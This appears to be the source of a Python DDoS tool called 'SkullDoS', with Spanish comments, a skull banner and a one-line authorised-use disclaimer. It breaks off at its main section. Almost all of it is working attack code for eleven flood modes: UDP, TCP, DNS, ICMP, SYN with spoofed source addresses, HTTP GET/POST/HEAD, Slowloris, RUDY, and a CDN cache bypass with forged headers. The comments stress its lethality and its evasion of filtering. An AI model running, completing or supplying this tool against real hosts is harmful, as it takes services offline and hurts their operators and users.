"""
SkullDoS - Network Stress Testing Tool
Uso exclusivamente en infraestructura propia o con autorización explícita.
"""

import socket
import ssl
import struct
import urllib.request
import urllib.error
from threading import Thread, Lock
from random import randint, choices
import string
from time import time, sleep

from pystyle import *
from getpass import getpass as hinput


# ══════════════════════════════════════════════════════════════
#  MODO 1 — UDP FLOOD
# ══════════════════════════════════════════════════════════════

class UDPFlood:
    """
    Envía una avalancha de paquetes UDP a la IP/puerto objetivo.
    Satura el ancho de banda del destino y agota recursos de red.
    No requiere respuesta del servidor (fire-and-forget).
    """

    def __init__(self, ip, port, force, threads):
        self.ip      = ip
        self.port    = port
        self.force   = force
        self.threads = threads
        self.on      = False
        self._lock   = Lock()
        self.sent    = 0
        self.total   = 0
        self.start   = 0
        self.data    = b"x" * self.force

    def _make_socket(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
        s.setblocking(False)
        return s

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, duration):
        sleep(duration)
        self.stop()

    def _send(self):
        s    = self._make_socket()
        data = self.data
        ip   = self.ip
        port = self.port
        local_sent = 0
        i = 0
        while self.on:
            try:
                p = port or randint(1, 65535)
                s.sendto(data, (ip, p))
                local_sent += len(data)
            except BlockingIOError:
                pass
            except Exception:
                pass
            i += 1
            if i >= 1000:
                with self._lock:
                    self.sent += local_sent
                local_sent = 0
                i = 0
        with self._lock:
            self.sent += local_sent

    def _info(self, duration=None):
        interval = 1.0
        prev = 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                cur = self.sent
            diff_mb = (cur - prev) * 8 / 1_000_000
            self.total += diff_mb / 8 / 1_000
            prev = cur
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{round(diff_mb)} {white}Mb/s  "
                f"{purple}-{white} Total: {fluo}{round(self.total, 2)} {white}Gb  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')

    def stop(self):
        self.on = False


# ══════════════════════════════════════════════════════════════
#  MODO 2 — HTTP GET FLOOD
# ══════════════════════════════════════════════════════════════

class HTTPGetFlood:
    """
    Envía peticiones HTTP GET continuas al servidor web.
    Cada petición consume CPU, memoria y una conexión en el servidor.
    Efectivo para estresar aplicaciones web y servidores HTTP.
    """

    def __init__(self, url, threads, timeout=5):
        self.url     = url
        self.threads = threads
        self.timeout = timeout
        self.on      = False
        self._lock   = Lock()
        self.ok      = 0
        self.err     = 0
        self.start   = 0

        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode    = ssl.CERT_NONE

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        headers = {
            "User-Agent":      f"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Accept":          "text/html,application/xhtml+xml,*/*;q=0.8",
            "Accept-Language": "es-ES,es;q=0.9,en;q=0.8",
            "Cache-Control":   "no-cache",
            "Pragma":          "no-cache",
        }
        while self.on:
            try:
                req = urllib.request.Request(
                    self.url + f"?_={randint(0, 999999)}",
                    headers=headers
                )
                with urllib.request.urlopen(req, timeout=self.timeout,
                                            context=self._ctx) as r:
                    r.read()
                with self._lock:
                    self.ok += 1
            except Exception:
                with self._lock:
                    self.err += 1

    def stop(self):
        self.on = False

    @property
    def total(self):
        return self.ok + self.err

    def _info(self, duration=None):
        interval = 1.0
        prev_ok, prev_err = 0, 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                ok, err = self.ok, self.err
            rps_ok  = ok  - prev_ok
            rps_err = err - prev_err
            prev_ok, prev_err = ok, err
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{rps_ok} req/s{white}(ok) "
                f"{fluo2}{rps_err}{white}(err)  "
                f"{purple}-{white} Total: {fluo}{ok + err}{white} req  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 3 — HTTP POST FLOOD
# ══════════════════════════════════════════════════════════════

class HTTPPostFlood:
    """
    Envía peticiones HTTP POST con cuerpo grande al servidor.
    Más costoso para el servidor que GET: fuerza a leer y procesar el body.
    Útil para estresar endpoints de formularios, APIs o uploads.
    """

    def __init__(self, url, threads, body_size=4096, timeout=5):
        self.url       = url
        self.threads   = threads
        self.body_size = body_size
        self.timeout   = timeout
        self.on        = False
        self._lock     = Lock()
        self.ok        = 0
        self.err       = 0
        self.start     = 0

        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode    = ssl.CERT_NONE
        self._payload = b"x" * self.body_size

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        headers = {
            "User-Agent":   "Mozilla/5.0",
            "Content-Type": "application/x-www-form-urlencoded",
        }
        while self.on:
            try:
                req = urllib.request.Request(
                    self.url,
                    data=self._payload,
                    headers=headers,
                    method="POST"
                )
                with urllib.request.urlopen(req, timeout=self.timeout,
                                            context=self._ctx) as r:
                    r.read()
                with self._lock:
                    self.ok += 1
            except Exception:
                with self._lock:
                    self.err += 1

    def stop(self):
        self.on = False

    @property
    def total(self):
        return self.ok + self.err

    def _info(self, duration=None):
        interval = 1.0
        prev_ok, prev_err = 0, 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                ok, err = self.ok, self.err
            rps_ok  = ok  - prev_ok
            rps_err = err - prev_err
            prev_ok, prev_err = ok, err
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{rps_ok} POST/s{white}(ok) "
                f"{fluo2}{rps_err}{white}(err)  "
                f"{purple}-{white} Payload: {fluo}{self.body_size}B  "
                f"{purple}-{white} Total: {fluo}{ok + err}{white} req  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 10}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 4 — SLOWLORIS
# ══════════════════════════════════════════════════════════════

class Slowloris:
    """
    Abre muchas conexiones TCP y las mantiene vivas enviando
    cabeceras HTTP incompletas cada pocos segundos.
    El servidor espera a que se complete la petición, agotando
    su límite de conexiones simultáneas. Muy efectivo contra
    Apache; menos contra nginx (que gestiona conexiones async).
    Bajo consumo de ancho de banda: letal con pocos recursos.
    """

    def __init__(self, host, port, connections, interval=10, use_tls=False):
        self.host        = host
        self.port        = port
        self.connections = connections
        self.interval    = interval
        self.use_tls     = use_tls
        self.on          = False
        self._lock       = Lock()
        self.alive       = 0
        self.dead        = 0
        self.start       = 0
        self._sockets    = []

    def _make_socket(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((self.host, self.port))
            if self.use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode    = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=self.host)
            # Cabecera HTTP incompleta (a propósito)
            s.send(f"GET /?{randint(0,99999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {self.host}\r\n".encode())
            s.send(b"User-Agent: Mozilla/5.0\r\n")
            s.send(b"Accept: */*\r\n")
            # NO enviamos \r\n final → el servidor espera indefinidamente
            return s
        except Exception:
            return None

    def flood(self, duration=None):
        self.on    = True
        self.start = time()

        # Abrir conexiones iniciales
        for _ in range(self.connections):
            s = self._make_socket()
            if s:
                self._sockets.append(s)
                with self._lock:
                    self.alive += 1

        Thread(target=self._keepalive, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _keepalive(self):
        """Cada `interval` segundos: envía una cabecera extra y repone muertas."""
        while self.on:
            sleep(self.interval)
            dead = []
            for s in list(self._sockets):
                try:
                    # Cabecera extra para mantener viva la conexión
                    s.send(f"X-Keep: {randint(0, 9999)}\r\n".encode())
                except Exception:
                    dead.append(s)

            # Reponer conexiones muertas
            for s in dead:
                self._sockets.remove(s)
                with self._lock:
                    self.alive -= 1
                    self.dead  += 1
                new = self._make_socket()
                if new:
                    self._sockets.append(new)
                    with self._lock:
                        self.alive += 1

    def stop(self):
        self.on = False
        for s in self._sockets:
            try:
                s.close()
            except Exception:
                pass

    @property
    def total_conn(self):
        return self.alive

    def _info(self, duration=None):
        while self.on:
            sleep(1)
            if not self.on:
                break
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            with self._lock:
                alive = self.alive
                dead  = self.dead
            print(stage(
                f"Conexiones vivas: {fluo}{alive}  "
                f"{white}Repuestas: {fluo2}{dead}  "
                f"{purple}-{white} Intervalo keepalive: {fluo}{self.interval}s  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 10}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 5 — TCP CONNECT FLOOD
# ══════════════════════════════════════════════════════════════

class TCPConnectFlood:
    """
    Abre y cierra conexiones TCP tan rápido como sea posible.
    Agota la tabla de conexiones del sistema operativo (SYN backlog,
    límite de file descriptors) sin necesitar privilegios de root.
    A diferencia del SYN flood, completa el handshake: difícil de
    filtrar por IP. Efectivo contra cualquier servicio TCP.
    """

    def __init__(self, ip, port, threads, timeout=3):
        self.ip      = ip
        self.port    = port
        self.threads = threads
        self.timeout = timeout
        self.on      = False
        self._lock   = Lock()
        self.ok      = 0
        self.err     = 0
        self.start   = 0

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        while self.on:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(self.timeout)
                s.connect((self.ip, self.port))
                s.close()
                with self._lock:
                    self.ok += 1
            except Exception:
                with self._lock:
                    self.err += 1

    def stop(self):
        self.on = False

    @property
    def total(self):
        return self.ok + self.err

    def _info(self, duration=None):
        interval = 1.0
        prev_ok, prev_err = 0, 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                ok, err = self.ok, self.err
            cps_ok  = ok  - prev_ok
            cps_err = err - prev_err
            prev_ok, prev_err = ok, err
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{cps_ok} conn/s{white}(ok) "
                f"{fluo2}{cps_err}{white}(err)  "
                f"{purple}-{white} Total: {fluo}{ok + err}{white} conn  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')



# ══════════════════════════════════════════════════════════════
#  MODO 6 — DNS FLOOD
# ══════════════════════════════════════════════════════════════

class DNSFlood:
    """
    Envía queries DNS UDP al puerto 53 del objetivo.
    Cada query solicita un dominio aleatorio, saturando el resolver
    y agotando su capacidad de procesamiento de peticiones.
    """

    def __init__(self, ip, threads, port=53):
        self.ip      = ip
        self.port    = port
        self.threads = threads
        self.on      = False
        self._lock   = Lock()
        self.sent    = 0
        self.start   = 0
        self._sock   = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    def _make_query(self):
        txid   = struct.pack('!H', randint(0, 65535))
        flags  = b'\x01\x00'
        counts = b'\x00\x01\x00\x00\x00\x00\x00\x00'
        label  = ''.join(chr(randint(97, 122)) for _ in range(10))
        qname  = bytes([10]) + label.encode() + b'\x03com\x00'
        qtype  = b'\x00\x01'
        qclass = b'\x00\x01'
        return txid + flags + counts + qname + qtype + qclass

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        while self.on:
            try:
                self._sock.sendto(self._make_query(), (self.ip, self.port))
                with self._lock:
                    self.sent += 1
            except Exception:
                pass

    def stop(self):
        self.on = False

    def _info(self, duration=None):
        interval = 1.0
        prev = 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                cur = self.sent
            rate = cur - prev
            prev = cur
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{rate} queries/s  "
                f"{purple}-{white} Total: {fluo}{cur}{white} pkts  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 7 — ICMP FLOOD  (requiere root)
# ══════════════════════════════════════════════════════════════

def _checksum(data):
    if len(data) % 2:
        data += b'\x00'
    s = sum(struct.unpack('!%dH' % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xffff)
    s += (s >> 16)
    return ~s & 0xffff


class ICMPFlood:
    """
    Envía paquetes ICMP Echo Request (ping) de gran tamaño al objetivo.
    Satura el ancho de banda y la CPU del host remoto.
    Requiere privilegios de root (raw socket).
    """

    def __init__(self, ip, threads, payload_size=1400):
        self.ip           = ip
        self.threads      = threads
        self.payload_size = payload_size
        self.on           = False
        self._lock        = Lock()
        self.sent         = 0
        self.total        = 0
        self.start        = 0
        self._data        = b'x' * payload_size

    def _make_packet(self):
        hdr  = struct.pack('!BBHHH', 8, 0, 0, randint(0, 65535), 1)
        chk  = _checksum(hdr + self._data)
        return struct.pack('!BBHHH', 8, 0, chk, randint(0, 65535), 1) + self._data

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        except PermissionError:
            return
        while self.on:
            try:
                pkt = self._make_packet()
                s.sendto(pkt, (self.ip, 0))
                with self._lock:
                    self.sent += len(pkt)
            except Exception:
                pass

    def stop(self):
        self.on = False

    def _info(self, duration=None):
        interval = 1.0
        prev = 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                cur = self.sent
            diff_mb = (cur - prev) * 8 / 1_000_000
            self.total += diff_mb / 8 / 1_000
            prev = cur
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{round(diff_mb)} {white}Mb/s  "
                f"{purple}-{white} Total: {fluo}{round(self.total, 2)} {white}Gb  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 8 — SYN FLOOD  (requiere root)
# ══════════════════════════════════════════════════════════════

class SYNFlood:
    """
    Envía paquetes TCP SYN con IP origen aleatoria sin completar el handshake.
    La tabla de half-open connections del objetivo se llena, denegando
    conexiones legítimas. Requiere privilegios de root (raw socket).
    """

    def __init__(self, ip, port, threads):
        self.ip      = ip
        self.port    = port
        self.threads = threads
        self.on      = False
        self._lock   = Lock()
        self.sent    = 0
        self.start   = 0

    def _random_ip(self):
        return '.'.join(str(randint(1, 254)) for _ in range(4))

    def _make_syn(self, src_ip):
        # IP header
        ip_ihl_ver = (4 << 4) + 5
        ip_header  = struct.pack('!BBHHHBBH4s4s',
            ip_ihl_ver, 0, 0, randint(0, 65535), 0,
            64, socket.IPPROTO_TCP, 0,
            socket.inet_aton(src_ip), socket.inet_aton(self.ip))
        # TCP header (SYN flag)
        sport      = randint(1024, 65535)
        seq        = randint(0, 2**32 - 1)
        tcp_hdr    = struct.pack('!HHLLBBHHH',
            sport, self.port, seq, 0,
            (5 << 4), 0x002, socket.htons(5840), 0, 0)
        # Checksum via pseudo-header
        psh        = struct.pack('!4s4sBBH',
            socket.inet_aton(src_ip), socket.inet_aton(self.ip),
            0, socket.IPPROTO_TCP, len(tcp_hdr))
        chk        = _checksum(psh + tcp_hdr)
        tcp_hdr    = struct.pack('!HHLLBBHHH',
            sport, self.port, seq, 0,
            (5 << 4), 0x002, socket.htons(5840), chk, 0)
        return ip_header + tcp_hdr

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except PermissionError:
            return
        while self.on:
            try:
                src = self._random_ip()
                pkt = self._make_syn(src)
                s.sendto(pkt, (self.ip, self.port))
                with self._lock:
                    self.sent += 1
            except Exception:
                pass

    def stop(self):
        self.on = False

    def _info(self, duration=None):
        interval = 1.0
        prev = 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                cur = self.sent
            rate = cur - prev
            prev = cur
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{rate} SYN/s  "
                f"{purple}-{white} Total: {fluo}{cur}{white} pkts  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 9 — HTTP HEAD FLOOD
# ══════════════════════════════════════════════════════════════

class HTTPHeadFlood:
    """
    Envía peticiones HTTP HEAD continuas al servidor web.
    HEAD obliga al servidor a procesar la petición y preparar
    headers sin enviar body: más req/s con menos ancho de banda.
    """

    def __init__(self, url, threads, timeout=5):
        self.url     = url
        self.threads = threads
        self.timeout = timeout
        self.on      = False
        self._lock   = Lock()
        self.ok      = 0
        self.err     = 0
        self.start   = 0
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode    = ssl.CERT_NONE

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _send(self):
        while self.on:
            try:
                req = urllib.request.Request(
                    self.url + f"?_={randint(0, 999999)}",
                    method="HEAD",
                    headers={"User-Agent": "Mozilla/5.0"}
                )
                with urllib.request.urlopen(req, timeout=self.timeout,
                                            context=self._ctx) as r:
                    r.read()
                with self._lock:
                    self.ok += 1
            except Exception:
                with self._lock:
                    self.err += 1

    def stop(self):
        self.on = False

    @property
    def total(self):
        return self.ok + self.err

    def _info(self, duration=None):
        interval = 1.0
        prev_ok, prev_err = 0, 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                ok, err = self.ok, self.err
            rps_ok  = ok  - prev_ok
            rps_err = err - prev_err
            prev_ok, prev_err = ok, err
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{rps_ok} HEAD/s{white}(ok) "
                f"{fluo2}{rps_err}{white}(err)  "
                f"{purple}-{white} Total: {fluo}{ok + err}{white} req  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 15}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 10 — RUDY  (R-U-Dead-Yet)
# ══════════════════════════════════════════════════════════════

class Rudy:
    """
    Envía peticiones POST con Content-Length enorme pero body
    goteado byte a byte. El servidor espera recibir el body
    completo, bloqueando sus worker threads indefinidamente.
    Devastador contra servidores síncronos (Apache, Tomcat).
    """

    def __init__(self, host, port, path, connections, interval=10, use_tls=False):
        self.host        = host
        self.port        = port
        self.path        = path
        self.connections = connections
        self.interval    = interval
        self.use_tls     = use_tls
        self.on          = False
        self._lock       = Lock()
        self.alive       = 0
        self.dead        = 0
        self.start       = 0
        self._sockets    = []

    def _make_conn(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((self.host, self.port))
            if self.use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode    = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=self.host)
            big_len = randint(1_000_000, 9_999_999)
            s.send(f"POST {self.path} HTTP/1.1\r\n".encode())
            s.send(f"Host: {self.host}\r\n".encode())
            s.send(b"Content-Type: application/x-www-form-urlencoded\r\n")
            s.send(f"Content-Length: {big_len}\r\n".encode())
            s.send(b"User-Agent: Mozilla/5.0\r\n\r\n")
            s.send(b"X")
            return s
        except Exception:
            return None

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.connections):
            s = self._make_conn()
            if s:
                self._sockets.append(s)
                with self._lock:
                    self.alive += 1
        Thread(target=self._drip, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _drip(self):
        while self.on:
            sleep(self.interval)
            dead = []
            for s in list(self._sockets):
                try:
                    s.send(b"X")
                except Exception:
                    dead.append(s)
            for s in dead:
                self._sockets.remove(s)
                with self._lock:
                    self.alive -= 1
                    self.dead  += 1
                new = self._make_conn()
                if new:
                    self._sockets.append(new)
                    with self._lock:
                        self.alive += 1

    def stop(self):
        self.on = False
        for s in self._sockets:
            try:
                s.close()
            except Exception:
                pass

    def _info(self, duration=None):
        while self.on:
            sleep(1)
            if not self.on:
                break
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            with self._lock:
                alive = self.alive
                dead  = self.dead
            print(stage(
                f"Workers bloqueados: {fluo}{alive}  "
                f"{white}Repuestos: {fluo2}{dead}  "
                f"{purple}-{white} Drip cada: {fluo}{self.interval}s  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 10}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  MODO 11 — CACHE BYPASS FLOOD
# ══════════════════════════════════════════════════════════════

class CacheBypassFlood:
    """
    GET con User-Agent y parámetros de query únicos en cada petición.
    Impide que CDN/proxies (Cloudflare, Varnish, Nginx) sirvan caché:
    cada request llega al servidor origen. Efectivo contra sitios
    con capa CDN que de otro modo absorberían el tráfico.
    """

    _AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1",
        "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1",
        "curl/7.88.1",
    ]

    def __init__(self, url, threads, timeout=5):
        self.url     = url
        self.threads = threads
        self.timeout = timeout
        self.on      = False
        self._lock   = Lock()
        self.ok      = 0
        self.err     = 0
        self.start   = 0
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode    = ssl.CERT_NONE

    def flood(self, duration=None):
        self.on    = True
        self.start = time()
        for _ in range(self.threads):
            Thread(target=self._send, daemon=True).start()
        Thread(target=self._info, args=(duration,), daemon=True).start()
        if duration:
            Thread(target=self._stopper, args=(duration,), daemon=True).start()

    def _stopper(self, d):
        sleep(d)
        self.stop()

    def _rand(self, n=8):
        return ''.join(choices(string.ascii_lowercase, k=n))

    def _send(self):
        while self.on:
            try:
                url = self.url + f"?{self._rand(6)}={self._rand(8)}&_={randint(0, 999999)}"
                req = urllib.request.Request(url, headers={
                    "User-Agent":      self._AGENTS[randint(0, len(self._AGENTS) - 1)],
                    "Cache-Control":   "no-cache, no-store",
                    "Pragma":          "no-cache",
                    "Accept-Encoding": "identity",
                    "X-Forwarded-For": f"{randint(1,254)}.{randint(1,254)}.{randint(1,254)}.{randint(1,254)}",
                })
                with urllib.request.urlopen(req, timeout=self.timeout,
                                            context=self._ctx) as r:
                    r.read()
                with self._lock:
                    self.ok += 1
            except Exception:
                with self._lock:
                    self.err += 1

    def stop(self):
        self.on = False

    @property
    def total(self):
        return self.ok + self.err

    def _info(self, duration=None):
        interval = 1.0
        prev_ok, prev_err = 0, 0
        while self.on:
            sleep(interval)
            if not self.on:
                break
            with self._lock:
                ok, err = self.ok, self.err
            rps_ok  = ok  - prev_ok
            rps_err = err - prev_err
            prev_ok, prev_err = ok, err
            elapsed = int(time() - self.start)
            dur_str = f"/{duration}s" if duration else ""
            print(stage(
                f"{fluo}{rps_ok} req/s{white}(ok) "
                f"{fluo2}{rps_err}{white}(err)  "
                f"{purple}-{white} Bypass caché activo  "
                f"{purple}-{white} {fluo}{elapsed}{dur_str}{white}s{' ' * 10}"
            ), end='\r')


# ══════════════════════════════════════════════════════════════
#  UI
# ══════════════════════════════════════════════════════════════

banner = r"""
            ___           _,.---,---.,_
            |         ,;~'             '~;,
            |       ,;                     ;,
   Frontal  |      ;                         ; ,--- Supraorbital Foramen
    Bone    |     ,'                         /'
            |    ,;                        /' ;,
            |    ; ;      .           . <-'  ; |
            |__  | ;   ______       ______   ;<----- Coronal Suture
           ___   |  '/~"     ~" . "~     "~\'  |
           |     |  ~  ,-~~~^~, | ,~^~~~-,  ~  |
 Maxilla,  |      |   |        }:{        | <------ Orbit
Nasal and  |      |   l       / | \       !   |
Zygomatic  |      .~  (__,.--" .^. "--.,__)  ~.
  Bones    |      |    ----;' / | \ `;-<--------- Infraorbital Foramen
           |__     \__.       \/^\/       .__/
              ___   V| \                 / |V <--- Mastoid Process
              |      | |T~\___!___!___/~T| |
              |      | |`IIII_I_I_I_IIII'| |
     Mandible |      |  \,III I I I III,/  |
              |       \   `~~~~~~~~~~'    /
              |         \   .       . <-x---- Mental Foramen
              |__         \.    ^    ./
                            ^~~~^~~~^
"""

fluo    = Col.light_red
fluo2   = Col.light_blue
white   = Col.white
blue    = Col.StaticMIX((Col.blue, Col.black))
bpurple = Col.StaticMIX((Col.purple, Col.black, blue))
purple  = Col.StaticMIX((Col.purple, blue, Col.white))

MODES = {
    "1":  ("UDP Flood",          "Satura ancho de banda con paquetes UDP"),
    "2":  ("TCP Connect Flood",  "Abre/cierra conexiones TCP rápidamente"),
    "3":  ("DNS Flood",          "Inunda servidor DNS con queries UDP al puerto 53"),
    "4":  ("ICMP Flood",         "Ping flood con paquetes grandes (requiere root)"),
    "5":  ("SYN Flood",          "Envía SYNs sin completar handshake (requiere root)"),
    "6":  ("HTTP GET Flood",     "Bombardea el servidor web con peticiones GET"),
    "7":  ("HTTP POST Flood",    "Envía POST con body grande al servidor web"),
    "8":  ("Slowloris",          "Mantiene conexiones abiertas agotando el límite del servidor"),
    "9":  ("HTTP HEAD Flood",    "GET sin body, mayor velocidad de peticiones"),
    "10": ("Rudy",               "POST con body byte a byte, bloquea workers del servidor"),
    "11": ("Cache Bypass Flood", "GET con params únicos, fuerza hits al servidor origen"),
}

LAYER_GROUPS = [
    ("Capa 3/4  \u00b7  Red / Transporte", ["1", "2", "3", "4", "5"]),
    ("Capa 7    \u00b7  Aplicaci\u00f3n",  ["6", "7", "8", "9", "10", "11"]),
]


def init():
    System.Size(150, 45)
    System.Title("SkullDoS - Stress Tester")
    Cursor.HideCursor()


init()


def stage(text, symbol='...'):
    return f" {Col.Symbol(symbol, white, purple, '{', '}')} {white}{text}"


def error(text, start='\n'):
    hinput(f"{start} {Col.Symbol('!', fluo, white)} {fluo}{text}")
    exit()


def ask(prompt, symbol='+'):
    return input(stage(f"{prompt} {purple}->{fluo2} ", symbol))


def resolve_target(raw):
    raw = raw.strip().rstrip('/')
    if raw.startswith('http://') or raw.startswith('https://'):
        from urllib.parse import urlparse
        p      = urlparse(raw)
        scheme = p.scheme
        host   = p.hostname
        path   = p.path or '/'
        port   = p.port or (443 if scheme == 'https' else 80)
    else:
        host   = raw
        scheme = 'http'
        path   = '/'
        port   = 80

    try:
        ip = socket.gethostbyname(host)
    except Exception:
        error(f"No se pudo resolver '{host}' a una IP.")
        ip = None

    return ip, host, scheme, path, port


def ask_duration():
    d = ask(f"Duración en segundos [{white}enter = infinito, Ctrl+C para parar{purple}]")
    print()
    if d == '':
        return None
    try:
        v = int(d)
        if v < 1:
            raise ValueError
        return v
    except ValueError:
        error("Duración inválida.")


def ask_threads(default=100):
    t = ask(f"Hilos concurrentes [{white}enter = {default}{purple}]")
    print()
    if t == '':
        return default
    try:
        v = int(t)
        if v < 1:
            raise ValueError
        return v
    except ValueError:
        error("Número de hilos inválido.")


def wait_and_stop(engine):
    try:
        while engine.on:
            sleep(1)
    except KeyboardInterrupt:
        engine.stop()


# ══════════════════════════════════════════════════════════════
#  MAIN
